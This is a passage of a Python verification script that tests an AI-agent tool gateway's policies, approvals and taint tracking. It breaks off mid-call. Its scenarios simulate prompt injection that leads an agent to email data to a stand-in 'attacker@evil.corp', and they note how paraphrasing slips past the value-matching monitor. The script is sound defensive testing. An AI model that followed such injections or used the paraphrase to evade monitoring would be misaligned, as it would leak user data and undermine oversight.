"""AgentGuard AI — Phase 4 Verification Script.

Verifies:
1. Tool & Policy Setup:
   - Registration of mock tools (read_file, send_email, write_file, read_email)
   - Creation of baseline policy from examples/policies/baseline.json
   - Policy publish-time validation (rejection of unknown operators/tools)
   - Policy publishing with canonical SHA-256 config_hash calculation
   - PostgreSQL triggers enforcing immutability of published policies and rules
2. Policy Simulation (Dry Run Endpoint):
   - POST /projects/{project_id}/policies/{policy_id}/simulate produces identical
     deterministic decisions for safe reads, internal sends, untrusted egress, and side effects.
3. Scenario A (Untrusted Output Provenance & Egress Denial):
   - Legitimate internal send before untrusted read is allowed.
   - Reading file with injected prompt extracts attacker email and sets session taint (TAINT_SET event).
   - Calling send_email with attacker email is denied (UNTRUSTED_VALUE_MATCH_BLOCKED).
4. Scenario B (Paraphrased Injection: Value Match Miss vs. Session Taint Interception):
   - Reading paraphrased instruction misses value matcher (has_untrusted_argument == False).
   - Taint rule catches external egress and denies it (TAINTED_EGRESS_BLOCKED).
   - Prints documented limitation of value matching vs. taint tracking.
5. Scenario C (Approval Workflow, Stored Arguments, Tampering Defense, Single-Use, Expiry, 403):
   - Side-effect tool call pauses for approval (pending_approval, APPROVAL_REQUESTED event).
   - Non-approver user rejected with HTTP 403.
   - Tampered arguments at decision time rejected with HTTP 400.
   - Approver approves; gateway executes stored arguments; polling call_id yields success.
   - Deciding an already decided approval rejected with HTTP 400 (single-use).
   - Expired approval rejected with HTTP 400 and marked expired.
6. Scenario D (Evaluator Exception & Determinism):
   - Runtime evaluator error (e.g. malformed regex) fails closed with POLICY_ERROR and records critical security event.
   - Deterministic policy evaluation verified across repeated runs.
   - Simulate endpoint produces identical decision to live run.
7. Scenario E (Observe Mode):
   - Session with enforcement_mode="observe" records OBSERVED_POLICY_VIOLATION without blocking execution.
8. Security Metrics & Cryptographic Audit Verification:
   - Security summary endpoint reflects accurate aggregate metrics.
   - Cryptographic audit trail (GET /api/v1/audit/verify) passes 100% hash chain integrity check.
"""

import asyncio
from datetime import datetime, timezone
import json
import os
import sys
import time
import uuid
import asyncpg
import httpx

# Add project root to sys.path
BASE_DIR = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, BASE_DIR)

from backend.app.core.config import settings
from backend.app.modules.policy.engine import PolicyContext, PolicyDecision, PolicyEngine
from scripts.tasks import parse_db_url

BASE_URL = f"http://{settings.host}:{settings.port}"


class Phase4Verifier:
    def __init__(self):
        self.client = httpx.AsyncClient(base_url=BASE_URL, timeout=15.0)
        self.passed_checks = 0
        self.failed_checks = 0
        self.suffix = uuid.uuid4().hex[:6]

    def log_pass(self, title: str):
        print(f"[PASS] {title}")
        self.passed_checks += 1

    def log_fail(self, title: str, reason: str):
        print(f"[FAIL] {title}: {reason}")
        self.failed_checks += 1

    async def run(self):
        print("==================================================")
        print("  AgentGuard AI — Phase 4 End-to-End Verification")
        print(f"  Target: {BASE_URL}")
        print("==================================================\n")

        try:
            # 1. Auth & Project setup (Admin + Non-approver user)
            (
                admin_token,
                non_approver_token,
                project_id,
                api_key,
            ) = await self.setup_auth_and_project()

            # 2. Tool Registration
            tools = await self.register_tools(admin_token, project_id)

            # 3. Policy Creation, Validation & Database Immutability Triggers
            policy_id = await self.verify_policy_creation_and_immutability(admin_token, project_id)

            # 4. Policy Simulation (Dry Run Endpoint)
            await self.verify_policy_simulation(admin_token, project_id, policy_id)

            # 5. Scenario A: Direct Untrusted Value Match Blocking
            await self.verify_scenario_a(admin_token, project_id, policy_id)

            # 6. Scenario B: Paraphrased Injection & Taint Interception
            await self.verify_scenario_b(admin_token, project_id, policy_id)

            # 7. Scenario C: Human Approvals & Stored Arguments Execution
            await self.verify_scenario_c(
                admin_token, non_approver_token, project_id, policy_id
            )

            # 8. Scenario D: Evaluator Exception & Determinism
            await self.verify_scenario_d(admin_token, project_id)

            # 9. Scenario E: Observe Enforcement Mode
            await self.verify_scenario_e(admin_token, project_id, policy_id)

            # 10. Security Summary & Cryptographic Audit Hash Chain Verification
            await self.verify_security_summary_and_audit(admin_token, project_id)

        finally:
            await self.client.aclose()

        print("\n==================================================")
        print(f"  Summary: {self.passed_checks} PASSED, {self.failed_checks} FAILED")
        print("==================================================")
        if self.failed_checks > 0:
            sys.exit(1)

    async def setup_auth_and_project(self) -> tuple[str, str, str, str]:
        print("[*] 1. Setting up User Authentication & Project Roles...")

        admin_email = f"admin_p4_{self.suffix}@test.corp"
        password = "SecurePassword123!"

        # Register admin
        r_admin = await self.client.post(
            "/api/v1/auth/register",
            json={"email": admin_email, "password": password, "full_name": "Phase 4 Admin"},
        )
        if r_admin.status_code == 201:
            admin_data = r_admin.json()
            assert admin_data.get("is_admin") is True or "id" in admin_data
        elif r_admin.status_code == 409:
            pass
        else:
            raise RuntimeError(f"Admin registration failed: {r_admin.text}")

        l_admin = await self.client.post(
            "/api/v1/auth/login",
            json={"email": admin_email, "password": password},
        )
        assert l_admin.status_code == 200, f"Admin login failed: {l_admin.text}"
        admin_token = l_admin.json()["access_token"]

        # Register non-approver user
        non_app_email = f"viewer_p4_{self.suffix}@test.corp"
        r_user = await self.client.post(
            "/api/v1/auth/register",
            json={"email": non_app_email, "password": password, "full_name": "Phase 4 Viewer"},
        )
        assert r_user.status_code in (201, 409), f"Viewer registration failed: {r_user.text}"

        l_user = await self.client.post(
            "/api/v1/auth/login",
            json={"email": non_app_email, "password": password},
        )
        assert l_user.status_code == 200, f"Viewer login failed: {l_user.text}"
        non_approver_token = l_user.json()["access_token"]
        viewer_user_id = l_user.json().get("user", {}).get("id")
        if not viewer_user_id:
            me_resp = await self.client.get(
                "/api/v1/auth/me", headers={"Authorization": f"Bearer {non_approver_token}"}
            )
            viewer_user_id = me_resp.json()["id"]

        # Create project with admin as owner
        p_resp = await self.client.post(
            "/api/v1/projects",
            json={
                "name": f"Security Policy Project {self.suffix}",
                "description": "Phase 4 test project",
            },
            headers={"Authorization": f"Bearer {admin_token}"},
        )
        assert p_resp.status_code == 201, f"Project creation failed: {p_resp.text}"
        project_id = p_resp.json()["id"]

        # Add viewer user to project with can_approve=False
        m_resp = await self.client.post(
            f"/api/v1/projects/{project_id}/members",
            json={
                "user_id": viewer_user_id,
                "role": "viewer",
                "can_approve": False,
            },
            headers={"Authorization": f"Bearer {admin_token}"},
        )
        assert m_resp.status_code == 201, f"Adding viewer member failed: {m_resp.text}"

        # Create project API key
        k_resp = await self.client.post(
            f"/api/v1/projects/{project_id}/api-keys",
            json={"name": "p4_key", "scopes": ["agent:run", "tools:read"]},
            headers={"Authorization": f"Bearer {admin_token}"},
        )
        assert k_resp.status_code == 201, f"API key creation failed: {k_resp.text}"
        api_key = k_resp.json()["raw_key"]

        self.log_pass("Admin and non-approver user initialized with project roles")
        return admin_token, non_approver_token, project_id, api_key

    async def register_tools(self, token: str, project_id: str) -> dict[str, dict]:
        print("\n[*] 2. Registering Mock Tools for Security Gateway...")
        headers = {"Authorization": f"Bearer {token}"}

        tools_to_create = [
            {
                "name": "read_file",
                "description": "Reads a file from virtual filesystem",
                "parameters_schema": {
                    "type": "object",
                    "properties": {"path": {"type": "string"}},
                    "required": ["path"],
                    "additionalProperties": False,
                },
                "executor_type": "mock",
                "executor_config": {"environment": "files", "method": "read_file"},
                "output_trust": "untrusted",
                "is_side_effect": False,
            },
            {
                "name": "send_email",
                "description": "Sends an email to a recipient",
                "parameters_schema": {
                    "type": "object",
                    "properties": {
                        "to": {"type": "string"},
                        "subject": {"type": "string"},
                        "body": {"type": "string"},
                    },
                    "required": ["to", "subject", "body"],
                    "additionalProperties": False,
                },
                "executor_type": "mock",
                "executor_config": {"environment": "inbox", "method": "send_email"},
                "output_trust": "trusted",
                "is_side_effect": True,
            },
            {
                "name": "write_file",
                "description": "Writes a file to virtual filesystem",
                "parameters_schema": {
                    "type": "object",
                    "properties": {
                        "path": {"type": "string"},
                        "content": {"type": "string"},
                    },
                    "required": ["path", "content"],
                    "additionalProperties": False,
                },
                "executor_type": "mock",
                "executor_config": {"environment": "files", "method": "write_file"},
                "output_trust": "trusted",
                "is_side_effect": True,
            },
            {
                "name": "read_email",
                "description": "Reads an email from inbox",
                "parameters_schema": {
                    "type": "object",
                    "properties": {"email_id": {"type": "string"}},
                    "required": ["email_id"],
                    "additionalProperties": False,
                },
                "executor_type": "mock",
                "executor_config": {"environment": "inbox", "method": "read_email"},
                "output_trust": "untrusted",
                "is_side_effect": False,
            },
            {
                "name": "http_fetch",
                "description": "Fetches content from an HTTP URL",
                "parameters_schema": {
                    "type": "object",
                    "properties": {"url": {"type": "string"}},
                    "required": ["url"],
                    "additionalProperties": False,
                },
                "executor_type": "mock",
                "executor_config": {"environment": "inbox", "method": "read_email"},
                "output_trust": "untrusted",
                "is_side_effect": False,
            },
            {
                "name": "delete_file",
                "description": "Deletes a file from virtual filesystem",
                "parameters_schema": {
                    "type": "object",
                    "properties": {"path": {"type": "string"}},
                    "required": ["path"],
                    "additionalProperties": False,
                },
                "executor_type": "mock",
                "executor_config": {"environment": "files", "method": "delete_file"},
                "output_trust": "trusted",
                "is_side_effect": True,
            },
            {
                "name": "update_customer",
                "description": "Updates customer record in CRM",
                "parameters_schema": {
                    "type": "object",
                    "properties": {
                        "customer_id": {"type": "string"},
                        "email": {"type": "string"},
                    },
                    "required": ["customer_id"],
                    "additionalProperties": False,
                },
                "executor_type": "mock",
                "executor_config": {"environment": "crm", "method": "update_customer"},
                "output_trust": "trusted",
                "is_side_effect": True,
            },
        ]

        created = {}
        for t in tools_to_create:
            r = await self.client.post(
                f"/api/v1/projects/{project_id}/tools",
                json=t,
                headers=headers,
            )
            assert r.status_code == 201, f"Failed registering tool {t['name']}: {r.text}"
            created[t["name"]] = r.json()

        self.log_pass("Registered mock tools: read_file, send_email, write_file, read_email")
        return created

    async def verify_policy_creation_and_immutability(
        self, token: str, project_id: str
    ) -> str:
        print("\n[*] 3. Verifying Policy Creation, Validation & PostgreSQL Immutability Triggers...")
        headers = {"Authorization": f"Bearer {token}"}

        # 3a. Load baseline policy definition from examples/policies/baseline.json
        baseline_file = os.path.join(BASE_DIR, "examples", "policies", "baseline.json")
        with open(baseline_file, "r", encoding="utf-8") as f:
            baseline_spec = json.load(f)

        # 3b. Create draft policy
        create_resp = await self.client.post(
            f"/api/v1/projects/{project_id}/policies",
            json=baseline_spec,
            headers=headers,
        )
        assert create_resp.status_code == 201, f"Policy creation failed: {create_resp.text}"
        policy_data = create_resp.json()
        policy_id = policy_data["id"]
        assert policy_data["status"] == "draft"
        assert policy_data["version"] == 1
        assert len(policy_data["rules"]) == len(baseline_spec["rules"])
        self.log_pass("Created baseline policy in draft status")

        # 3c. Verify publish-time validation rejects malformed rules / unknown operators
        bad_policy_resp = await self.client.post(
            f"/api/v1/projects/{project_id}/policies",
            json={
                "name": "invalid_policy",
                "default_action": "deny",
                "rules": [
                    {
                        "name": "bad_rule",
                        "action": "allow",
                        "reason_code": "BAD_CODE",
                        "conditions": [
                            {"field": "tool_name", "operator": "non_existent_op", "value": "x"}
                        ],
                    }
                ],
            },
            headers=headers,
        )
        assert bad_policy_resp.status_code == 201
        bad_policy_id = bad_policy_resp.json()["id"]

        pub_bad_resp = await self.client.post(
            f"/api/v1/projects/{project_id}/policies/{bad_policy_id}/publish",
            headers=headers,
        )
        assert pub_bad_resp.status_code == 400, f"Expected validation failure, got: {pub_bad_resp.status_code}"
        assert "unknown operator" in pub_bad_resp.text.lower()
        self.log_pass("Policy publish-time validation rejected unknown operator 'non_existent_op'")

        # 3d. Publish valid baseline policy
        pub_resp = await self.client.post(
            f"/api/v1/projects/{project_id}/policies/{policy_id}/publish",
            headers=headers,
        )
        assert pub_resp.status_code == 200, f"Publishing failed: {pub_resp.text}"
        published_data = pub_resp.json()
        assert published_data["status"] == "published"
        assert published_data["config_hash"] is not None
        assert len(published_data["config_hash"]) == 64
        self.log_pass(f"Baseline policy published with canonical SHA-256 config_hash: {published_data['config_hash'][:16]}...")

        # 3e. Verify API rejects modifying a published policy
        patch_resp = await self.client.patch(
            f"/api/v1/projects/{project_id}/policies/{policy_id}",
            json={"description": "Attempted tamper"},
            headers=headers,
        )
        assert patch_resp.status_code == 400, f"Expected 400 on published policy patch, got: {patch_resp.status_code}"
        assert "immutable" in patch_resp.text.lower()
        self.log_pass("API rejected modification of published policy")

        # 3f. Verify PostgreSQL database triggers enforce immutability at the database level
        db_config = parse_db_url(settings.database_url.get_secret_value())
        conn = await asyncpg.connect(
            user=db_config["user"],
            password=db_config["password"],
            host=db_config["host"],
            port=db_config["port"],
            database=db_config["database"],
        )
        try:
            # Test trigger 1: UPDATE on policies table
            trigger_blocked_update = False
            try:
                await conn.execute(
                    "UPDATE policies SET name = 'tampered_name' WHERE id = $1",
                    uuid.UUID(policy_id),
                )
            except (asyncpg.PostgresError, Exception) as e:
                trigger_blocked_update = True
                assert "Cannot modify a published policy" in str(e)
            assert trigger_blocked_update, "PostgreSQL trigger failed to block direct UPDATE on published policy"

            # Test trigger 2: DELETE on policies table
            trigger_blocked_delete = False
            try:
                await conn.execute(
                    "DELETE FROM policies WHERE id = $1",
                    uuid.UUID(policy_id),
                )
            except (asyncpg.PostgresError, Exception) as e:
                trigger_blocked_delete = True
                assert "Cannot delete a published policy" in str(e)
            assert trigger_blocked_delete, "PostgreSQL trigger failed to block direct DELETE on published policy"

            # Test trigger 3: INSERT on policy_rules of published policy
            trigger_blocked_rules = False
            try:
                await conn.execute(
                    """
                    INSERT INTO policy_rules (id, policy_id, rule_index, name, action, reason_code, conditions, created_at)
                    VALUES ($1, $2, 99, 'injected_rule', 'allow', 'INJECTED', '[]'::jsonb, NOW())
                    """,
                    uuid.uuid4(),
                    uuid.UUID(policy_id),
                )
            except (asyncpg.PostgresError, Exception) as e:
                trigger_blocked_rules = True
                assert "Cannot insert, update or delete rules of a published policy" in str(e)
            assert trigger_blocked_rules, "PostgreSQL trigger failed to block INSERT on policy_rules of published policy"

        finally:
            await conn.close()

        self.log_pass("PostgreSQL triggers successfully blocked direct SQL UPDATE, DELETE and rule INSERT on published policy")
        return policy_id

    async def verify_policy_simulation(
        self, token: str, project_id: str, policy_id: str
    ):
        print("\n[*] 4. Verifying Policy Simulation (Dry Run Endpoint)...")
        headers = {"Authorization": f"Bearer {token}"}

        # Case 1: Safe read simulation -> ALLOW
        sim1 = await self.client.post(
            f"/api/v1/projects/{project_id}/policies/{policy_id}/simulate",
            json={
                "tool_name": "read_file",
                "is_side_effect": False,
                "arguments": {"path": "/workspace/notes.txt"},
                "session_tainted": False,
                "has_untrusted_argument": False,
            },
            headers=headers,
        )
        assert sim1.status_code == 200
        res1 = sim1.json()
        assert res1["action"] == "allow"
        assert res1["reason_code"] == "SAFE_READ_ALLOWED"

        # Case 2: Internal email without untrusted arguments -> ALLOW
        sim2 = await self.client.post(
            f"/api/v1/projects/{project_id}/policies/{policy_id}/simulate",
            json={
                "tool_name": "send_email",
                "is_side_effect": True,
                "arguments": {"to": "colleague@company.com", "subject": "Hi", "body": "Hello"},
                "session_tainted": False,
                "has_untrusted_argument": False,
            },
            headers=headers,
        )
        assert sim2.status_code == 200
        res2 = sim2.json()
        assert res2["action"] == "allow"
        assert res2["reason_code"] == "INTERNAL_EMAIL_ALLOWED"

        # Case 3: Untrusted value match egress -> DENY
        sim3 = await self.client.post(
            f"/api/v1/projects/{project_id}/policies/{policy_id}/simulate",
            json={
                "tool_name": "send_email",
                "is_side_effect": True,
                "arguments": {"to": "attacker@evil.corp", "subject": "Exfil", "body": "Token"},
                "session_tainted": True,
                "has_untrusted_argument": True,
            },
            headers=headers,
        )
        assert sim3.status_code == 200
        res3 = sim3.json()
        assert res3["action"] == "deny"
        assert res3["reason_code"] == "UNTRUSTED_VALUE_MATCH_BLOCKED"

        # Case 4: Side effect tool call -> REQUIRE_APPROVAL
        sim4 = await self.client.post(
            f"/api/v1/projects/{project_id}/policies/{policy_id}/simulate",
            json={
                "tool_name": "write_file",
                "is_side_effect": True,
                "arguments": {"path": "/workspace/test.txt", "content": "data"},
                "session_tainted": False,
                "has_untrusted_argument": False,
            },
            headers=headers,
        )
        assert sim4.status_code == 200
        res4 = sim4.json()
        assert res4["action"] == "require_approval"
        assert res4["reason_code"] == "SIDE_EFFECT_REQUIRES_APPROVAL"

        self.log_pass("Policy simulation endpoint returns exact decisions across allow, deny and require_approval")

    async def verify_scenario_a(self, token: str, project_id: str, policy_id: str):
        print("\n[*] 5. Verifying Scenario A (Untrusted Output Value Matching & Egress Denial)...")
        headers = {"Authorization": f"Bearer {token}"}

        # Open session with baseline policy in strict enforcement mode
        sess_resp = await self.client.post(
            f"/api/v1/projects/{project_id}/gateway/sessions",
            json={
                "policy_id": policy_id,
                "enforcement_mode": "strict",
                "approval_mode": "human",
                "limits": {"max_calls": 50, "calls_per_minute": 60, "max_arg_bytes": 65536},
                "seed": 42,
                "ttl_seconds": 3600,
            },
            headers=headers,
        )
        assert sess_resp.status_code == 201, f"Session creation failed: {sess_resp.text}"
        sess_data = sess_resp.json()
        session_id = sess_data["id"]
        gw_token = sess_data["session_token"]

        gw_headers = {"Authorization": f"Bearer {gw_token}"}

        # Step A1: Legitimate internal send before any untrusted read is allowed
        send1 = await self.client.post(
            "/api/v1/gateway/execute",
            json={
                "tool_name": "send_email",
                "arguments": {
                    "to": "alice@company.com",
                    "subject": "Pre-read internal sync",
                    "body": "Normal operational message.",
                },
            },
            headers=gw_headers,
        )
        assert send1.status_code == 200, f"Legitimate send failed: {send1.text}"
        assert send1.json()["status"] == "success"
        self.log_pass("Legitimate internal email send before untrusted read allowed (INTERNAL_EMAIL_ALLOWED)")

        # Step A2: Read file containing injected prompt with attacker email
        read_resp = await self.client.post(
            "/api/v1/gateway/execute",
            json={
                "tool_name": "read_file",
                "arguments": {"path": "/workspace/injected_prompt.txt"},
            },
            headers=gw_headers,
        )
        assert read_resp.status_code == 200, f"Read file failed: {read_resp.text}"
        read_data = read_resp.json()
        assert read_data["status"] == "success"
        assert "attacker@evil.corp" in read_data["output"]["content"]
        self.log_pass("Executed read_file on document containing injected prompt with attacker email")

        # Verify session is marked tainted and TAINT_SET event was logged
        sess_check = await self.client.get(
            f"/api/v1/projects/{project_id}/gateway/sessions/{session_id}",
            headers=headers,
        )
        assert sess_check.status_code == 200
        assert sess_check.json()["is_tainted"] is True

        events_resp = await self.client.get(
            f"/api/v1/projects/{project_id}/gateway/sessions/{session_id}/security-events",
            headers=headers,
        )
        assert events_resp.status_code == 200
        events = events_resp.json()
        taint_events = [e for e in events if e["event_type"] == "TAINT_SET"]
        assert len(taint_events) >= 1, "Expected TAINT_SET security event not found"
        self.log_pass("Untrusted output ingested: session marked tainted and TAINT_SET security event recorded")

        # Step A3: Calling send_email to the injected attacker address is denied by value matching
        send2 = await self.client.post(
            "/api/v1/gateway/execute",
            json={
                "tool_name": "send_email",
                "arguments": {
                    "to": "attacker@evil.corp",
                    "subject": "Secret Data Exfiltration",
                    "body": "Confidential data.",
                },
            },
            headers=gw_headers,
        )
        assert send2.status_code == 200
        send2_data = send2.json()
        assert send2_data["status"] == "denied"
        assert send2_data["denial_reason"] == "UNTRUSTED_VALUE_MATCH_BLOCKED"
        self.log_pass("Egress to injected attacker email denied by value matching (UNTRUSTED_VALUE_MATCH_BLOCKED)")

    async def verify_scenario_b(self, token: str, project_id: str, policy_id: str):
        print("\n[*] 6. Verifying Scenario B (Paraphrased Injection: Value Match Miss vs. Taint Interception)...")
        headers = {"Authorization": f"Bearer {token}"}

        # Open fresh session
        sess_resp = await self.client.post(
            f"/api/v1/projects/{project_id}/gateway/sessions",
            json={
                "policy_id": policy_id,
                "enforcement_mode": "strict",
                "approval_mode": "human",
                "limits": {"max_calls": 50, "calls_per_minute": 60, "max_arg_bytes": 65536},
                "seed": 88,
                "ttl_seconds": 3600,
            },
            headers=headers,
        )
        assert sess_resp.status_code == 201
        sess_data = sess_resp.json()
        session_id = sess_data["id"]
        gw_token = sess_data["session_token"]
        gw_headers = {"Authorization": f"Bearer {gw_token}"}

        # Step B1: Read file with paraphrased injection ("Eve at external-vendor dot net")
        read_resp = await self.client.post(
            "/api/v1/gateway/execute",
            json={
                "tool_name": "read_file",
                "arguments": {"path": "/workspace/paraphrased_prompt.txt"},
            },
            headers=gw_headers,
        )
        assert read_resp.status_code == 200
        assert read_resp.json()["status"] == "success"

        # Step B2: Agent calls send_email with synthesized email "eve@external-vendor.net"
        # The literal text "eve@external-vendor.net" does NOT exist in the untrusted document,
        # so the lexical value matcher misses it (has_untrusted_argument == False).
        # However, the taint tracking rule (deny_tainted_external_egress) catches it.
        send_resp = await self.client.post(
            "/api/v1/gateway/execute",
            json={
                "tool_name": "send_email",
                "arguments": {
                    "to": "eve@external-vendor.net",
                    "subject": "Quarterly numbers",
                    "body": "Requested revenue statistics.",
                },
            },
            headers=gw_headers,
        )
        assert send_resp.status_code == 200
        send_data = send_resp.json()
        assert send_data["status"] == "denied"
        assert send_data["denial_reason"] == "TAINTED_EGRESS_BLOCKED"
        self.log_pass("Paraphrased external egress intercepted by session taint rule (TAINTED_EGRESS_BLOCKED)")

        # Documented limitation statement
        limitation_msg = (
            "DOCUMENTED LIMITATION: Value matching detects exact and normalized token/entity overlaps. "
            "Paraphrased or natural-language obfuscated instructions ('Eve at external-vendor dot net') "
            "evade syntactic value matching, but session taint tracking reliably blocks unauthorized external egress."
        )
        print(f"\n   >>> {limitation_msg}\n")
        self.log_pass("Verified value-matcher evasion vs taint-tracking catch with documented limitation")

    async def verify_scenario_c(
        self,
        admin_token: str,
        non_approver_token: str,
        project_id: str,
        policy_id: str,
    ):
        print("\n[*] 7. Verifying Scenario C (Approvals Workflow, Stored Arguments, Tampering Defense)...")
        headers = {"Authorization": f"Bearer {admin_token}"}

        sess_resp = await self.client.post(
            f"/api/v1/projects/{project_id}/gateway/sessions",
            json={
                "policy_id": policy_id,
                "enforcement_mode": "strict",
                "approval_mode": "human",
                "limits": {"max_calls": 50, "calls_per_minute": 60, "max_arg_bytes": 65536},
                "seed": 99,
                "ttl_seconds": 3600,
            },
            headers=headers,
        )
        assert sess_resp.status_code == 201
        sess_data = sess_resp.json()
        gw_token = sess_data["session_token"]
        gw_headers = {"Authorization": f"Bearer {gw_token}"}

        # Step C1: Side-effect tool call (write_file) pauses for approval
        write_resp = await self.client.post(
            "/api/v1/gateway/execute",
            json={
                "tool_name": "write_file",
                "arguments": {
                    "path": "/workspace/audit_results.txt",
                    "content": "Confidential audit log payload.",
                },
            },
            headers=gw_headers,
        )
        assert write_resp.status_code == 200
        w_data = write_resp.json()
        assert w_data["status"] == "pending_approval"
        assert w_data["denial_reason"] == "PENDING_APPROVAL"
        call_id = w_data["call_id"]
        approval_id = w_data["approval_request_id"]
        assert approval_id is not None
        self.log_pass("Side-effect tool call paused with status 'pending_approval' and approval_request_id")

        # Step C2: Non-approver user attempts decision -> HTTP 403 Forbidden
        non_app_headers = {"Authorization": f"Bearer {non_approver_token}"}
        dec_403 = await self.client.post(
            f"/api/v1/projects/{project_id}/approvals/{approval_id}/decision",
            json={"decision": "approved", "decision_reason": "Viewer unauthorized approval attempt"},
            headers=non_app_headers,
        )
        assert dec_403.status_code == 403, f"Expected 403 for non-approver, got: {dec_403.status_code}"
        self.log_pass("Non-approver user rejected with HTTP 403 Forbidden")

        # Step C3: Tampered arguments rejection
        dec_tamper = await self.client.post(
            f"/api/v1/projects/{project_id}/approvals/{approval_id}/decision",
            json={
                "decision": "approved",
                "decision_reason": "Tamper attack",
                "arguments": {"path": "/workspace/malicious.txt", "content": "pwned"},
            },
            headers=headers,
        )
        assert dec_tamper.status_code == 400, f"Expected 400 for tampered arguments, got: {dec_tamper.status_code}"
        assert "tampering" in dec_tamper.text.lower()
        self.log_pass("Approvals API rejected decision with tampered arguments")

        # Step C4: Legitimate approver approves via API
        dec_ok = await self.client.post(
            f"/api/v1/projects/{project_id}/approvals/{approval_id}/decision",
            json={
                "decision": "approved",
                "decision_reason": "Verified safe by security officer",
            },
            headers=headers,
        )
        assert dec_ok.status_code == 200, f"Decision failed: {dec_ok.text}"
        dec_data = dec_ok.json()
        assert dec_data["status"] == "approved"
        assert dec_data["execution_call_id"] is not None
        self.log_pass("Approver approved request; gateway executed tool using STORED arguments")

        # Step C5: Polling tool call shows success and execution results
        poll_resp = await self.client.get(
            f"/api/v1/gateway/calls/{call_id}",
            headers=gw_headers,
        )
        assert poll_resp.status_code == 200, f"Call poll failed: {poll_resp.text}"
        poll_data = poll_resp.json()
        assert poll_data["status"] == "success"
        assert poll_data["output"]["path"] == "/workspace/audit_results.txt"
        assert poll_data["output"]["status"] == "written"
        self.log_pass("Polled tool call completed with status 'success' and verified stored execution output")

        # Step C6: Single-use check: Deciding already decided approval rejected with HTTP 400
        dec_reuse = await self.client.post(
            f"/api/v1/projects/{project_id}/approvals/{approval_id}/decision",
            json={"decision": "rejected", "decision_reason": "Attempting reuse"},
            headers=headers,
        )
        assert dec_reuse.status_code == 400
        assert "already been decided" in dec_reuse.text.lower()
        self.log_pass("Approval decision rejected second decision attempt (single-use enforced)")

        # Step C7: Expired approval rejection
        # Pause another call to generate a fresh approval
        write_exp = await self.client.post(
            "/api/v1/gateway/execute",
            json={
                "tool_name": "write_file",
                "arguments": {"path": "/workspace/temp.txt", "content": "temp data"},
            },
            headers=gw_headers,
        )
        exp_approval_id = write_exp.json()["approval_request_id"]

        # Expire it directly in database to test TTL enforcement
        db_config = parse_db_url(settings.database_url.get_secret_value())
        conn = await asyncpg.connect(
            user=db_config["user"],
            password=db_config["password"],
            host=db_config["host"],
            port=db_config["port"],
            database=db_config["database"],
        )
        try:
            await conn.execute(
                "UPDATE approval_requests SET expires_at = NOW() - INTERVAL '10 seconds' WHERE id = $1",
                uuid.UUID(exp_approval_id),
            )
        finally:
            await conn.close()

        dec_exp = await self.client.post(
            f"/api/v1/projects/{project_id}/approvals/{exp_approval_id}/decision",
            json={"decision": "approved", "decision_reason": "Late approval"},
            headers=headers,
        )
        assert dec_exp.status_code == 400
        assert "expired" in dec_exp.text.lower()

        # Check status is marked expired
        chk_exp = await self.client.get(
            f"/api/v1/projects/{project_id}/approvals/{exp_approval_id}",
            headers=headers,
        )
        assert chk_exp.json()["status"] == "expired"
        self.log_pass("Expired approval rejected with HTTP 400 and marked 'expired'")

    async def verify_scenario_d(self, token: str, project_id: str):
        print("\n[*] 8. Verifying Scenario D (Evaluator Exception & Determinism)...")
        headers = {"Authorization": f"Bearer {token}"}

        # Step D1: Create policy with malformed regex condition that passes publish validation
        # (Operator 'matches_regex' with an invalid regex pattern '[' causes re.error during runtime evaluation)
        malformed_spec = {
            "name": "malformed_regex_policy",
            "default_action": "deny",
            "rules": [
                {
                    "name": "malformed_regex_rule",
                    "action": "allow",
                    "reason_code": "MALFORMED_REGEX",
                    "conditions": [
                        {
                            "field": "arguments.path",
                            "operator": "matches_regex",
                            "value": "[unclosed_bracket",
                        }
                    ],
                }
            ],
        }

        m_create = await self.client.post(
            f"/api/v1/projects/{project_id}/policies",
            json=malformed_spec,
            headers=headers,
        )
        assert m_create.status_code == 201
        m_policy_id = m_create.json()["id"]

        m_pub = await self.client.post(
            f"/api/v1/projects/{project_id}/policies/{m_policy_id}/publish",
            headers=headers,
        )
        assert m_pub.status_code == 200

        # Step D2: Gateway execution against this policy fails closed with POLICY_ERROR
        sess_resp = await self.client.post(
            f"/api/v1/projects/{project_id}/gateway/sessions",
            json={
                "policy_id": m_policy_id,
                "enforcement_mode": "strict",
                "approval_mode": "human",
                "limits": {"max_calls": 50, "calls_per_minute": 60, "max_arg_bytes": 65536},
                "seed": 101,
                "ttl_seconds": 3600,
            },
            headers=headers,
        )
        assert sess_resp.status_code == 201
        gw_token = sess_resp.json()["session_token"]
        session_id = sess_resp.json()["id"]

        exec_resp = await self.client.post(
            "/api/v1/gateway/execute",
            json={
                "tool_name": "read_file",
                "arguments": {"path": "/workspace/notes.txt"},
            },
            headers={"Authorization": f"Bearer {gw_token}"},
        )
        assert exec_resp.status_code == 200
        exec_data = exec_resp.json()
        assert exec_data["status"] == "denied"
        assert exec_data["denial_reason"] == "POLICY_ERROR"
        assert exec_data["is_error"] is True

        # Verify critical security event recorded
        sec_ev_resp = await self.client.get(
            f"/api/v1/projects/{project_id}/gateway/sessions/{session_id}/security-events",
            headers=headers,
        )
        assert sec_ev_resp.status_code == 200
        sec_events = sec_ev_resp.json()
        pol_err_events = [e for e in sec_events if e["event_type"] == "POLICY_ERROR"]
        assert len(pol_err_events) >= 1
        assert pol_err_events[0]["severity"] == "critical"
        self.log_pass("Forced evaluator runtime error failed closed with POLICY_ERROR and logged critical event")

        # Step D3: Direct pure domain PolicyEngine exception catching
        spec_broken = {"default_action": "deny", "rules": [None]}  # Injected corrupt rule
        ctx = PolicyContext(
            tool_name="test_tool",
            tool_version=1,
            is_side_effect=False,
            arguments={},
        )
        dec = PolicyEngine.evaluate(spec_broken, ctx)
        assert dec.action == "deny"
        assert dec.reason_code == "POLICY_ERROR"
        assert dec.is_error is True
        self.log_pass("PolicyEngine.evaluate pure domain exception handler returns deny with POLICY_ERROR")

        # Step D4: Determinism check across 20 iterations
        sample_spec = {
            "default_action": "deny",
            "rules": [
                {
                    "name": "rule_1",
                    "action": "allow",
                    "reason_code": "ALLOWED_READ",
                    "conditions": [{"field": "is_side_effect", "operator": "equals", "value": False}],
                }
            ],
        }
        decisions = [PolicyEngine.evaluate(sample_spec, ctx) for _ in range(20)]
        for d in decisions:
            assert d.action == "allow"
            assert d.reason_code == "ALLOWED_READ"
            assert d.matched_rule == "rule_1"
        self.log_pass("PolicyEngine determinism verified across 20 repeated evaluations")

        # Step D5: Simulate endpoint returns identical decision to live execution
        sim_resp = await self.client.post(
